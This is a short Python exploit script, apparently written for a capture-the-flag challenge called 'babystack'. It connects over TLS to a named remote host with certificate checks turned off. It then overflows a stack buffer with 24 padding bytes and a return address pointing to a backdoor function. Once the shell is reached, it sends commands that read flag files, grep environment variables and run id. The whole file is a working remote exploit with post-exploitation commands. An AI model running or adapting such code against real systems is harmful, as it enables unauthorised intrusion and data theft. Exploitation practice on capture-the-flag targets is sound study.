#!/usr/bin/env python3
# babystack 远程打靶 —— 宿主机直连（标准库）
import socket, ssl, time, struct

host = "nji5p32c4v5ybswkpxaydhyx2m.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997
OFFSET = 24
BACKDOOR = 0x401187  # skip push rbp for stack alignment

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)
s.settimeout(5)

def recvuntil(marker, timeout=5):
    data = b""
    s.settimeout(timeout)
    while marker not in data:
        try:
            d = s.recv(4096)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

print("PROMPT:", repr(recvuntil(b"Input: ")))
payload = b"A" * OFFSET + struct.pack("<Q", BACKDOOR)
s.sendall(payload)          # exactly 32 bytes (read 0x20)
time.sleep(0.3)
s.sendall(b"cat /flag* /flag.txt /home/*/flag* /root/flag* flag* 2>/dev/null; echo '---ENV---'; env | grep -i flag; id\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
print("=== OUTPUT ===")
print(out.decode(errors='replace'))
s.close()
